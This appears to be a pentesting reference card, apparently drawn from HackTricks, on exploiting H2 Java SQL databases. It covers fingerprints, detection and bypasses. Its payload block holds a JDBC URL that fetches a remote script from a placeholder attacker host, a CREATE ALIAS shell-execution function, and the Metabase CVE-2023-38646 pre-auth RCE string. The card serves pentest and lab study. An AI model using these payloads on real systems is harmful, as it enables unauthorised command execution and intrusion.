# H2 Java SQL Database

`network-services-pentesting/pentesting-web/h2-java-sql-database.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/h2-java-sql-database.md)

> H2 is an embedded/server Java SQL database whose JDBC URL features (INIT/RUNSCRIPT) and Java-backed ALIAS functions turn SQL access or connection-string control into OS command execution and pre-auth RCE.

## Fire when you see (fingerprints)
- H2 Console connection form / login page (JDBC URL + user + password fields)
- JDBC URLs of shape jdbc:h2:mem:..., jdbc:h2:tcp://..., jdbc:h2:file:...
- Apache NiFi DBCPConnectionPool / HikariCPConnectionPool config pages exposing an editable H2 JDBC URL (NiFi <=1.21.0, CVE-2023-34468)
- Metabase database-connection JSON with a 'details'/'db' field accepting a connection string (CVE-2023-38646)
- Java app stack with embedded database; 'org.h2' classes / h2*.jar on classpath
- Default behaviour: connecting to a nonexistent embedded DB creates it and makes the supplied user its admin


## Detection
- Identify whether the app lets you edit an H2 JDBC URL (connection-pool / DB config page)
- Check H2 Console reachability; note remote DB creation is disabled by default unless explicitly enabled
- In NiFi, check whether the user can create/schedule processors like ExecuteProcess (already = OS command exec without the H2 bug)
- Serve a poc.sql from a simple HTTP server and watch access logs to confirm the INIT=RUNSCRIPT fetch fired


## Exploitation
- JDBC URL / connection-pool injection: set URL to jdbc:h2:mem:maint;INIT=RUNSCRIPT FROM 'http://ATTACKER/poc.sql' then force a NEW connection (disable/re-enable pool, restart job, trigger reconnect)
- CREATE ALIAS registering a Java method to run Runtime.getRuntime().exec() -> OS command execution
- Connection-string injection in Metabase creating a JavaScript trigger -> pre-auth RCE (CVE-2023-38646)
- RCE with direct DB access: H2 aliases expose Java methods when attacker can run SQL with sufficient privilege


## Escalation
- SQL execution -> OS command execution via CREATE ALIAS SHELLEXEC
- Use bash -c wrapper to preserve redirects/pipes/& for reverse-shell payloads
- Pre-auth RCE on Metabase via unauthenticated setup/connection-test endpoint


## Bypasses
- MODE=MSSQLServer and escaped semicolons (\;) inside the connection string to smuggle TRACE_LEVEL_SYSTEM_OUT + CREATE TRIGGER past parsing
- zip:/app/metabase.jar!/sample-database.db reference to point at a bundled sample DB file for the injection


## Payloads
```
jdbc:h2:mem:maint;INIT=RUNSCRIPT FROM 'http://ATTACKER/poc.sql'
CREATE ALIAS SHELLEXEC AS $$ String shellexec(String cmd) ... Runtime.getRuntime().exec({"bash","-c",cmd}) ... $$; CALL SHELLEXEC('id');
Metabase: details.db = zip:/app/metabase.jar!/sample-database.db;MODE=MSSQLServer;TRACE_LEVEL_SYSTEM_OUT=1\;CREATE TRIGGER IAMPWNED BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS $$//javascript\nnew java.net.URL('https://example.com/pwn').openConnection().getContentLength()\n$$--=x\;
```


## Tools
- H2 Console
- simple HTTP server (to host poc.sql)


## Notes
- NiFi 1.22.0 rejects H2 JDBC URLs for the vulnerable DBCP/Hikari surface
- Stop scheduled tasks while iterating payloads since some apps reconnect and refetch the script repeatedly
- Technique appeared in HTB Hawk (console access) and HTB Helix (H2 path)


## Related
- CVE-2023-34468 (Apache NiFi)
- CVE-2023-38646 (Metabase pre-auth RCE)
- sql-injection
